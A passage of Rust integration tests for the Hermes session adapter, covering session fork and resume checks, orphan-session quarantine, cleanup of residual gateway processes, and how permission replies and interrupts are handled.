            .adopt_session(adopt_request(
                &fixture,
                &session_id,
                Some(&fixture.other_workspace)
            ))
            .await,
        Err(AdapterError::SessionBindingChanged(_))
    ));
    assert!(matches!(
        adapter
            .resume_session(adopt_request(
                &fixture,
                &session_id,
                Some(&fixture.other_workspace)
            ))
            .await,
        Err(AdapterError::SessionBindingChanged(_))
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/load"), 0);
    assert_eq!(method_count(&log, "session/resume"), 0);
    // Fork into a directory outside the allowlist is refused before send.
    let outside = temp_workdir();
    let outside_dir = std::fs::canonicalize(outside.path()).unwrap();
    assert!(matches!(
        fork(
            &adapter,
            clowder_daemon::acp::HermesForkRequest {
                parent_session_id: session_id.clone(),
                directory: outside_dir,
                model: fixture.model.clone(),
            }
        )
        .await,
        Err(AdapterError::InvalidDirectory(_))
    ));
    assert_eq!(
        method_count(&read_log(&fixture.log_path), "session/fork"),
        0
    );
    assert_eq!(adapter.quarantined_session_count().await, 0);
    // Matching cwd: load and resume each reach the wire exactly once.
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    adapter
        .resume_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/load"), 1);
    assert_eq!(method_count(&log, "session/resume"), 1);
    adapter.shutdown().await;

    // Fresh adapter: the persisted cwd binding is checked before send too.
    let fixture = make_fixture(
        &json!({
            "list_sessions": [{"sessionId": "fake-session-1", "cwd": fixture.workspace.to_string_lossy().into_owned()}],
            "load": {"replay": text_replay("hello-world", "hello-world")}
        }),
        false,
    );
    let adapter = launch(&fixture, "cross-cwd-fresh", launch_options(None, None))
        .await
        .unwrap();
    assert!(matches!(
        adapter
            .adopt_session(adopt_request(
                &fixture,
                "fake-session-1",
                Some(&fixture.other_workspace)
            ))
            .await,
        Err(AdapterError::SessionBindingChanged(_))
    ));
    assert!(matches!(
        adapter
            .resume_session(adopt_request(
                &fixture,
                "fake-session-1",
                Some(&fixture.other_workspace)
            ))
            .await,
        Err(AdapterError::SessionBindingChanged(_))
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/load"), 0);
    assert_eq!(method_count(&log, "session/resume"), 0);
    adapter.shutdown().await;
}

// ---- fork / resume / close (R4) -------------------------------------------------------------

async fn fork(
    adapter: &Hermes,
    request: clowder_daemon::acp::HermesForkRequest,
) -> Result<clowder_daemon::adapter::SessionCreateOutcome, AdapterError> {
    adapter.fork_session(request).await
}

#[tokio::test]
async fn hermes_fork_invalid_cwd_orphan_is_detected() {
    // The upstream errors but already created a child: the orphan is detected
    // through `session/list`, quarantined locally and the fork fails with
    // `session_mapping_missing`. No close/delete RPC is ever attempted.
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "fork": {"mode": "error_orphan", "orphan_ids": ["fake-orphan"]},
            "load": {"replay": text_replay("hello-world", "hello-world")}
        }),
        false,
    );
    let adapter = launch(&fixture, "fork-orphan", launch_options(None, None))
        .await
        .unwrap();
    let parent = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let error = fork(
        &adapter,
        clowder_daemon::acp::HermesForkRequest {
            parent_session_id: parent.clone(),
            directory: fixture.workspace.clone(),
            model: fixture.model.clone(),
        },
    )
    .await
    .expect_err("orphan-producing fork must fail");
    assert!(matches!(error, AdapterError::SessionNotOwned(_)), "{error}");
    assert!(error.to_string().contains("fork_orphan_after_invalid_cwd"));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("fork_orphan_after_invalid_cwd")
    );
    assert_eq!(adapter.quarantined_session_count().await, 1);
    assert!(adapter.is_session_quarantined("fake-orphan").await);
    assert!(!adapter.is_session_quarantined(&parent).await);
    // The orphan is refused for load/resume/prompt without touching the wire.
    assert!(matches!(
        adapter
            .adopt_session(adopt_request(&fixture, "fake-orphan", None))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    assert!(matches!(
        adapter
            .resume_session(adopt_request(&fixture, "fake-orphan", None))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    assert!(matches!(
        adapter
            .open_turn("fake-orphan", turn_request(&fixture, "x"))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/load"), 0);
    assert_eq!(method_count(&log, "session/prompt"), 0);
    assert_eq!(method_count(&log, "session/close"), 0);
    assert!(
        !log.iter()
            .any(|entry| entry.get("method").is_some_and(|method| {
                method
                    .as_str()
                    .is_some_and(|method| method.contains("delete") || method.contains("close"))
            }))
    );
    // The parent is unaffected.
    let mut turn = adapter
        .open_turn(&parent, turn_request(&fixture, "still mine"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    adapter.shutdown().await;

    // Clean error (no orphan): the original protocol error, nothing quarantined.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "fork": {"mode": "error_clean"}}),
        false,
    );
    let adapter = launch(&fixture, "fork-clean-error", launch_options(None, None))
        .await
        .unwrap();
    let parent = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let error = fork(
        &adapter,
        clowder_daemon::acp::HermesForkRequest {
            parent_session_id: parent,
            directory: fixture.workspace.clone(),
            model: fixture.model.clone(),
        },
    )
    .await
    .expect_err("clean error");
    assert!(matches!(error, AdapterError::Protocol(_)));
    assert_eq!(adapter.quarantined_session_count().await, 0);
    adapter.shutdown().await;

    // Successful fork: a new child id with the parent's history and no
    // replay, bound to the validated cwd.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "fork": {"mode": "ok", "child_id": "fake-child"}}),
        false,
    );
    let adapter = launch(&fixture, "fork-ok", launch_options(None, None))
        .await
        .unwrap();
    let parent = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let outcome = fork(
        &adapter,
        clowder_daemon::acp::HermesForkRequest {
            parent_session_id: parent.clone(),
            directory: fixture.workspace.clone(),
            model: fixture.model.clone(),
        },
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(outcome.info.id, "fake-child");
    assert_ne!(outcome.info.id, parent);
    let caps = outcome.capabilities.unwrap();
    assert_eq!(caps.interactions, vec!["permission".to_owned()]);
    assert!(caps.supports_interrupt && caps.supports_history_replay);
    assert_eq!(adapter.quarantined_session_count().await, 0);
    let mut turn = adapter
        .open_turn("fake-child", turn_request(&fixture, "hi"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    assert_eq!(
        read_log(&fixture.log_path)
            .iter()
            .rfind(|entry| entry.get("method") == Some(&json!("session/prompt")))
            .unwrap()["params"]["sessionId"],
        json!("fake-child")
    );
    adapter.shutdown().await;

    // Success with an extra unexpected new id: the extra is quarantined and
    // the whole fork needs verification (zero side effects not provable).
    let fixture = make_fixture(
        &json!({"fork": {"mode": "ok_with_extra", "child_id": "fake-child", "orphan_ids": ["fake-extra"]}}),
        false,
    );
    let adapter = launch(&fixture, "fork-extra", launch_options(None, None))
        .await
        .unwrap();
    let parent = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let error = fork(
        &adapter,
        clowder_daemon::acp::HermesForkRequest {
            parent_session_id: parent,
            directory: fixture.workspace.clone(),
            model: fixture.model.clone(),
        },
    )
    .await
    .expect_err("extra ids need verification");
    assert!(matches!(error, AdapterError::SessionNotOwned(_)));
    assert!(adapter.is_session_quarantined("fake-extra").await);
    // S4: the child itself cannot prove zero side effects either, so it is
    // quarantined as well and never adoptable.
    assert!(adapter.is_session_quarantined("fake-child").await);
    assert!(matches!(
        adapter
            .open_turn("fake-child", turn_request(&fixture, "x"))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    assert!(matches!(
        adapter
            .adopt_session(adopt_request(&fixture, "fake-child", None))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    adapter.shutdown().await;

    // S4: a fork that answered ok but could not be finished (no model
    // catalog) leaves a child upstream with unprovable side effects: it is
    // quarantined, never bound, and nothing is sent for it.
    let fixture = make_fixture(
        &json!({"fork": {"mode": "ok", "child_id": "fake-child", "no_models": true}}),
        false,
    );
    let adapter = launch(&fixture, "fork-unfinished", launch_options(None, None))
        .await
        .unwrap();
    let parent = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let error = fork(
        &adapter,
        clowder_daemon::acp::HermesForkRequest {
            parent_session_id: parent.clone(),
            directory: fixture.workspace.clone(),
            model: fixture.model.clone(),
        },
    )
    .await
    .expect_err("an unfinished child must not be returned");
    assert!(
        matches!(error, AdapterError::ModelUnavailable { .. }),
        "{error}"
    );
    assert!(adapter.is_session_quarantined("fake-child").await);
    assert!(!adapter.is_session_quarantined(&parent).await);
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("fork_orphan_after_invalid_cwd")
    );
    assert!(matches!(
        adapter
            .open_turn("fake-child", turn_request(&fixture, "x"))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    assert_eq!(
        method_count(&read_log(&fixture.log_path), "session/close"),
        0
    );
    adapter.shutdown().await;
}

fn spawn_fake_client(work: &Path, scenario: &Value) -> AcpClient {
    let script = write_fake(work, scenario);
    let mut cmd = Command::new(PYTHON);
    cmd.arg(&script)
        .env_clear()
        .env("PATH", "/usr/local/bin:/usr/bin:/bin")
        .env("HOME", work)
        .env("TMPDIR", work);
    let process = BoundedStdioProcess::spawn(cmd, StdioShutdownPolicy::default()).unwrap();
    let stdout = process.take_stdout().unwrap();
    AcpClient::new(process, stdout)
}

#[tokio::test]
async fn hermes_session_close_is_unsupported() {
    // Transport: `session/close` is not an allowed request method, so it is
    // refused locally and never written; `session/fork`/`session/resume` are.
    let work = temp_workdir();
    let client = spawn_fake_client(work.path(), &json!({}));
    client.initialize().await.unwrap();
    let error = client
        .request(
            "session/close",
            json!({"sessionId": "x"}),
            Duration::from_secs(5),
        )
        .await
        .unwrap_err();
    assert_eq!(error, AcpError::UnknownMethod);
    assert!(!client.is_closed());
    let fork = client
        .request(
            "session/fork",
            json!({"sessionId": "fake-session-1", "cwd": work.path(), "mcpServers": []}),
            Duration::from_secs(5),
        )
        .await
        .unwrap();
    assert_eq!(fork.result.get("sessionId"), Some(&json!("fake-child")));
    let resume = client
        .request(
            "session/resume",
            json!({"sessionId": "fake-session-1", "cwd": work.path(), "mcpServers": []}),
            Duration::from_secs(5),
        )
        .await
        .unwrap();
    assert!(resume.result.get("sessionId").is_none());
    let _ = client.shutdown().await;
    let log = read_log(&work.path().join("fake-requests.log"));
    assert!(
        !log.iter()
            .any(|entry| entry.get("method") == Some(&json!("session/close")))
    );
    assert_eq!(method_count(&log, "session/fork"), 1);
    assert_eq!(method_count(&log, "session/resume"), 1);

    // Adapter: `close_session` is a fixed `Unsupported`; lifecycle paths never
    // send it either.
    let fixture = make_fixture(&json!({"prompt_scripts": [{"behavior": "text"}]}), false);
    let adapter = launch(&fixture, "close-unsupported", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    assert!(matches!(
        adapter.close_session(&session_id).await,
        Err(AdapterError::Unsupported(_))
    ));
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "x"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    adapter.shutdown().await;
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/close"), 0);
}

// ---- gateway ownership ----------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_gateway_residual_is_tracked_by_hermes_home() {
    // Two sessions, two isolated homes. Residual processes are attributed by
    // `HERMES_HOME` (+ ppid tree), never by name/pgid, so cleaning one
    // session never touches the other, an unrelated `HERMES_HOME` process or
    // the host gateway.
    let fixture_a = make_fixture(&json!({"children": [{}, {"ignore_sigterm": true}]}), false);
    let fixture_b = make_fixture(&json!({"children": [{}]}), false);
    let adapter_a = launch(&fixture_a, "gateway-a", launch_options(None, None))
        .await
        .unwrap();
    let adapter_b = launch(&fixture_b, "gateway-b", launch_options(None, None))
        .await
        .unwrap();
    let pids_a: Vec<u32> = wait_for_file(&fixture_a.pids_path, Duration::from_secs(5))
        .await
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|pid| pid.as_u64().map(|pid| pid as u32))
        .collect();
    let pids_b: Vec<u32> = wait_for_file(&fixture_b.pids_path, Duration::from_secs(5))
        .await
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|pid| pid.as_u64().map(|pid| pid as u32))
        .collect();
    assert_eq!(pids_a.len(), 2);
    assert_eq!(pids_b.len(), 1);
    let home_a = find_hermes_home(&fixture_a.root);
    let home_b = find_hermes_home(&fixture_b.root);
    let attributed_a = find_hermes_home_processes(&home_a);
    let attributed_b = find_hermes_home_processes(&home_b);
    for pid in &pids_a {
        assert!(
            attributed_a.contains(pid),
            "a's child {pid} must be attributed to a's home"
        );
        assert!(!attributed_b.contains(pid));
    }
    for pid in &pids_b {
        assert!(attributed_b.contains(pid));
        assert!(!attributed_a.contains(pid));
    }
    let unrelated_home = fixture_a.root.join("unrelated-home");
    let mut unrelated = Command::new("/bin/sleep")
        .arg("30")
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("HERMES_HOME", &unrelated_home)
        .spawn()
        .unwrap();
    let unrelated_pid = unrelated.id();
    assert!(pid_alive(unrelated_pid));
    // Before cleanup the residual is live and needs verification.
    let residual = classify_residual(&home_a);
    assert!(matches!(residual, GatewayResidual::Processes { .. }));
    assert!(residual.needs_verification());
    assert_eq!(residual.code(), "gateway_residual");

    // Shutdown A (agent EOF → residual children): bounded SIGTERM → SIGKILL
    // for the stubborn one → rescan. B and the unrelated process survive.
    tokio::time::timeout(Duration::from_secs(12), adapter_a.shutdown())
        .await
        .expect("bounded shutdown");
    for pid in &pids_a {
        assert!(
            wait_pid_dead(*pid, Duration::from_secs(2)).await,
            "a's child {pid} must be cleaned"
        );
    }
    assert!(find_hermes_home_processes(&home_a).is_empty());
    for pid in &pids_b {
        assert!(pid_alive(*pid), "b's child {pid} must survive a's cleanup");
    }
    assert!(
        pid_alive(unrelated_pid),
        "unrelated HERMES_HOME process must survive"
    );
    assert_eq!(
        adapter_a.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: Vec::new()
        })
    );

    // Stale lock/state files may remain in the isolated home; they are part
    // of the home-level check but prove neither cleanup nor residual.
    std::fs::write(
        home_a.join("gateway.lock"),
        format!(
            "{{\"pid\": 1, \"hermes_home\": {}, \"kind\": \"hermes-gateway\", \"argv\": []}}",
            json!(home_a.to_string_lossy())
        ),
    )
    .unwrap();
    std::fs::write(home_a.join("gateway_state.json"), "{}").unwrap();
    assert_eq!(
        stale_gateway_files(&home_a),
        vec!["gateway.lock", "gateway_state.json"]
    );
    let residual = classify_residual(&home_a);
    assert_eq!(
        residual,
        GatewayResidual::Clean {
            stale_files: vec!["gateway.lock", "gateway_state.json"]
        }
    );
    assert!(!residual.needs_verification());
    // A lock naming this home with a live but unattributed pid cannot be
    // proven ours: verification is required and nothing is signalled.
    let mut foreign = Command::new("/bin/sleep")
        .arg("30")
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("HERMES_HOME", fixture_a.root.join("other-home"))
        .spawn()
        .unwrap();
    let foreign_pid = foreign.id();
    std::fs::write(
        home_a.join("gateway.pid"),
        format!(
            "{{\"pid\": {foreign_pid}, \"hermes_home\": {}}}",
            json!(home_a.to_string_lossy())
        ),
    )
    .unwrap();
    let residual = classify_residual(&home_a);
    assert_eq!(
        residual,
        GatewayResidual::UnattributedRecordedPid {
            recorded_pid: foreign_pid
        }
    );
    assert!(residual.needs_verification());
    assert!(
        pid_alive(foreign_pid),
        "unattributed pid is never signalled"
    );
    let _ = foreign.kill();
    let _ = foreign.wait();
    std::fs::remove_file(home_a.join("gateway.pid")).unwrap();
    let _ = unrelated.kill();
    let _ = unrelated.wait();

    // B shuts down independently and leaves nothing behind.
    tokio::time::timeout(Duration::from_secs(12), adapter_b.shutdown())
        .await
        .expect("bounded shutdown");
    assert!(find_hermes_home_processes(&home_b).is_empty());
    assert_eq!(
        adapter_b.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: Vec::new()
        })
    );
    assert!(find_hermes_home_processes(&home_a).is_empty());

    // Direct bounded cleanup: SIGTERM, then starttime-verified SIGKILL for a
    // process that ignores SIGTERM, then a rescan that finds nothing.
    let tag_home = fixture_a.root.join("direct-cleanup-home");
    let mut normal = Command::new("/bin/sleep")
        .arg("120")
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("HERMES_HOME", &tag_home)
        .spawn()
        .unwrap();
    let mut stubborn = Command::new("/usr/bin/python3")
        .arg("-c")
        .arg("import signal,time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(120)")
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("HERMES_HOME", &tag_home)
        .spawn()
        .unwrap();
    let (normal_pid, stubborn_pid) = (normal.id(), stubborn.id());
    tokio::time::sleep(Duration::from_millis(150)).await;
    assert!(pid_alive(normal_pid) && pid_alive(stubborn_pid));
    let report = tokio::task::spawn_blocking(move || {
        cleanup_hermes_home_processes(&tag_home, Duration::from_millis(400))
    })
    .await
    .unwrap();
    assert!(report.platform_supported);
    assert!(report.matched.contains(&normal_pid) && report.matched.contains(&stubborn_pid));
    assert!(report.sigterm_sent >= 2);
    assert!(report.sigkill_sent >= 1);
    assert!(report.residual.is_empty());
    assert!(!pid_alive(normal_pid) && !pid_alive(stubborn_pid));
    let _ = normal.wait();
    let _ = stubborn.wait();
}

// ---- transport seams (#102 protocol minimum) ------------------------------------------------

#[tokio::test]
async fn hermes_transport_surfaces_only_permission_and_elicitation_and_bounds_replay() {
    // Default initialize does not declare elicitation.form; explicit opt-in does.
    let work = temp_workdir();
    let client = spawn_fake_client(work.path(), &json!({}));
    client.initialize().await.unwrap();
    let log = read_log(&work.path().join("fake-requests.log"));
    assert_eq!(
        log[0]["params"]["clientCapabilities"]["elicitation"],
        Value::Null
    );
    let _ = client.shutdown().await;
    let work2 = temp_workdir();
    let client = spawn_fake_client(work2.path(), &json!({}));
    client.initialize_with_elicitation_form(true).await.unwrap();
    let log = read_log(&work2.path().join("fake-requests.log"));
    assert_eq!(
        log[0]["params"]["clientCapabilities"]["elicitation"]["form"],
        json!(true)
    );
    let _ = client.shutdown().await;

    // `session/close` never leaves the client; replay retention is bounded.
    let work3 = temp_workdir();
    let client = spawn_fake_client(
        work3.path(),
        &json!({"load": {"replay": [
            {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": "x"}},
            {"sessionUpdate": "tool_call", "toolCallId": "t", "kind": "execute"},
            {"sessionUpdate": "tool_call_update", "toolCallId": "t", "status": "failed"}
        ]}}),
    );
    client.initialize().await.unwrap();
    let reply = client
        .request(
            "session/load",
            json!({"sessionId": "fake-session-1", "cwd": work3.path(), "mcpServers": []}),
            Duration::from_secs(5),
        )
        .await
        .unwrap();
    assert_eq!(reply.replay_updates, 3);
    assert_eq!(reply.replay_frames.len(), 3);
    assert!(!reply.replay_truncated);
    assert!(
        reply
            .replay_frames
            .iter()
            .all(|frame| frame.get("update").is_some())
    );
    let _ = client.shutdown().await;

    // Retention is bounded: a replay above the frame bound is marked
    // truncated instead of being partially retained, and the adapter fails
    // closed into `history_replay_truncated` on such a load.
    let work = temp_workdir();
    let client = spawn_fake_client(
        work.path(),
        &json!({"load": {"replay_flood": ACP_MAX_REPLAY_FRAMES + 1}}),
    );
    client.initialize().await.unwrap();
    let reply = client
        .request(
            "session/load",
            json!({"sessionId": "fake-session-1", "cwd": work.path(), "mcpServers": []}),
            Duration::from_secs(20),
        )
        .await
        .unwrap();
    assert!(reply.replay_truncated);
    assert!(reply.replay_frames.len() <= ACP_MAX_REPLAY_FRAMES);
    let _ = client.shutdown().await;
    let fixture = make_fixture(&json!({}), false);
    write_scenario(
        &fixture,
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {"replay_flood": ACP_MAX_REPLAY_FRAMES + 1}
        }),
    );
    let adapter = launch(&fixture, "replay-truncated", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("truncated retention must fail closed");
    assert!(error.to_string().contains("history_replay_truncated"));
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_transport_surfaces_server_requests_and_rejects_the_rest_fail_closed() {
    // `session/request_permission` is surfaced for an explicit adapter reply;
    // the transport itself never answers it.
    let work = temp_workdir();
    let client = spawn_fake_client(work.path(), &json!({"prompt": {"behavior": "permission"}}));
    client.initialize().await.unwrap();
    let mut turn = client
        .begin_turn(
            "session/prompt",
            json!({"sessionId": "fake-session-1", "prompt": [{"type": "text", "text": "hi"}]}),
        )
        .await
        .unwrap();
    let id = loop {
        match turn.next_frame(Duration::from_secs(5)).await.unwrap() {
            AcpTurnFrame::Update(_) => continue,
            AcpTurnFrame::ServerRequest { id, method, params } => {
                assert_eq!(method, "session/request_permission");
                assert!(
                    params
                        .as_ref()
                        .and_then(|params| params.get("toolCall"))
                        .is_some()
                );
                break id;
            }
            other => panic!("unexpected frame before the permission: {other:?}"),
        }
    };
    client
        .reply_result(
            &id,
            json!({"outcome": {"outcome": "selected", "optionId": "deny"}}),
        )
        .unwrap();
    let response = loop {
        match turn.next_frame(Duration::from_secs(5)).await.unwrap() {
            AcpTurnFrame::Update(_) => continue,
            AcpTurnFrame::Response(result) => break result,
            other => panic!("unexpected frame after the reply: {other:?}"),
        }
    };
    assert_eq!(
        response.get("stopReason").and_then(Value::as_str),
        Some("end_turn")
    );
    let log = read_log(&work.path().join("fake-requests.log"));
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1);
    assert_eq!(
        replies[0]["reply"]["result"]["outcome"]["optionId"],
        json!("deny")
    );
    let _ = client.shutdown().await;

    // Any other server request is rejected by the transport with -32601 and
    // only reported (`ServerRequestRejected`), so the adapter cannot reply twice.
    let work = temp_workdir();
    let client = spawn_fake_client(
        work.path(),
        &json!({"prompt": {"behavior": "unknown_request", "method": "fs/read_text_file", "after_minus32601": "end_turn"}}),
    );
    client.initialize().await.unwrap();
    let mut turn = client
        .begin_turn(
            "session/prompt",
            json!({"sessionId": "fake-session-1", "prompt": [{"type": "text", "text": "hi"}]}),
        )
        .await
        .unwrap();
    let mut rejected = None;
    loop {
        match turn.next_frame(Duration::from_secs(5)).await.unwrap() {
            AcpTurnFrame::Update(_) => continue,
            AcpTurnFrame::ServerRequestRejected { method } => rejected = Some(method),
            AcpTurnFrame::ServerRequest { .. } => panic!("unknown methods are never surfaced"),
            AcpTurnFrame::Response(_) => break,
        }
    }
    assert_eq!(rejected.as_deref(), Some("fs/read_text_file"));
    assert_eq!(client.rejected_server_requests(), 1);
    let log = read_log(&work.path().join("fake-requests.log"));
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1);
    assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
    let _ = client.shutdown().await;
}

// ---- review round 2 (#102 B1–B5 / S2–S5 regressions) ---------------------------------------

#[tokio::test]
async fn hermes_transport_answers_server_requests_before_the_handshake_completes() {
    // B1: a server request that arrives before the `initialize` response is
    // still answered with `-32601` (the public `reply_error` gate must not
    // turn it into `NotInitialized`), counted, and the handshake completes.
    let work = temp_workdir();
    let client = spawn_fake_client(
        work.path(),
        &json!({"pre_initialize_request": "fs/read_text_file"}),
    );
    let initialized = tokio::time::timeout(Duration::from_secs(10), client.initialize())
        .await
        .expect("the handshake must not stall on an early server request")
        .unwrap();
    assert_eq!(initialized.protocol_version, 1);
    assert!(initialized.load_session);
    assert_eq!(client.rejected_server_requests(), 1);
    assert!(!client.is_closed());
    // The connection is usable afterwards: a normal request round-trips.
    client
        .request(
            "session/load",
            json!({"sessionId": "fake-session-1", "cwd": work.path(), "mcpServers": []}),
            Duration::from_secs(5),
        )
        .await
        .unwrap();
    let log = read_log(&work.path().join("fake-requests.log"));
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1);
    assert_eq!(replies[0]["method"], json!("fs/read_text_file"));
    assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
    let _ = client.shutdown().await;

    // The public reply methods keep their initialization gate.
    let work = temp_workdir();
    let client = spawn_fake_client(work.path(), &json!({}));
    assert!(matches!(
        client.reply_error(&json!(1), -32601, "Method not found"),
        Err(AcpError::NotInitialized)
    ));
    assert!(matches!(
        client.reply_result(&json!(1), json!({})),
        Err(AcpError::NotInitialized)
    ));
    let _ = client.shutdown().await;
}

#[tokio::test]
async fn hermes_concurrent_replies_have_a_single_winner() {
    // S5.3: two replies racing for the same permission — exactly one wins
    // the claim, the other fails `InteractionNotPending`, and the wire sees
    // exactly one reply (the one matching the winner).
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "concurrent-reply", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    let (allow, deny) = tokio::join!(
        adapter.reply_permission(&session_id, &asked.id, PermissionDecision::Once, None),
        adapter.reply_permission(&session_id, &asked.id, PermissionDecision::Reject, None),
    );
    let winner = match (allow, deny) {
        (Ok(()), Err(AdapterError::InteractionNotPending)) => "allow_once",
        (Err(AdapterError::InteractionNotPending), Ok(())) => "deny",
        other => panic!("exactly one reply must win: {other:?}"),
    };
    assert!(matches!(
        adapter.get_permission(&session_id, &asked.id).await,
        Err(AdapterError::InteractionNotPending)
    ));
    collect_rest(&mut turn).await.unwrap();
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1, "exactly one reply reaches the wire");
    assert_eq!(
        replies[0]["reply"]["result"]["outcome"]["optionId"],
        json!(winner)
    );
    assert_eq!(
        std::fs::read_dir(&fixture.workspace)
            .unwrap()
            .flatten()
            .count(),
        usize::from(winner == "allow_once"),
        "only the winning decision has its side effect"
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_interrupt_clears_pending_and_refuses_replies_without_wire() {
    // B4.3: once the user stops the turn, every pending interaction of that
    // turn is dropped before the cancel goes out; later replies fail with
    // `InteractionNotPending` and nothing is written for the request.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "interrupt-pending", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    adapter
        .get_permission(&session_id, &asked.id)
        .await
        .unwrap();
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    for decision in [PermissionDecision::Once, PermissionDecision::Reject] {
        assert!(matches!(
            adapter
                .reply_permission(&session_id, &asked.id, decision, None)
                .await,
            Err(AdapterError::InteractionNotPending)
        ));
    }
    assert!(matches!(
        adapter
            .reply_form(&session_id, &asked.id, answer("x"))
            .await,
        Err(AdapterError::InteractionNotPending)
    ));
    assert!(matches!(
        adapter.get_permission(&session_id, &asked.id).await,
        Err(AdapterError::InteractionNotPending)
    ));
    // The agent abandons the tool on cancel: failed tool, cancelled terminal.
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(rest.iter().any(|event| matches!(
        event,
        AdapterEvent::ToolFailed { tool_call_id, .. } if tool_call_id == &asked.source.as_ref().unwrap().tool_call_id
    )));
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Interrupted { reason }) if reason == "user"
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(
        log.iter()
            .filter(|entry| entry["event"] == json!("cancel_received"))
            .count(),
        1
    );
    assert!(
        server_request_replies(&log).is_empty(),
        "no decision may be written after the stop"
    );
    assert!(!fixture.marker_path.exists());
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_prompt_timeout_tears_down_the_session_and_cleans_descendants() {
    // B4.1: a hung agent with a live tool child hits the prompt deadline.
    // The turn ends `Incomplete{timeout}` and the gated teardown closes the
    // client, kills the whole session tree and records the residual.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "hang", "tool": {"id": "native-tool-hang", "spawn": "sleep 120"}}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "prompt-timeout",
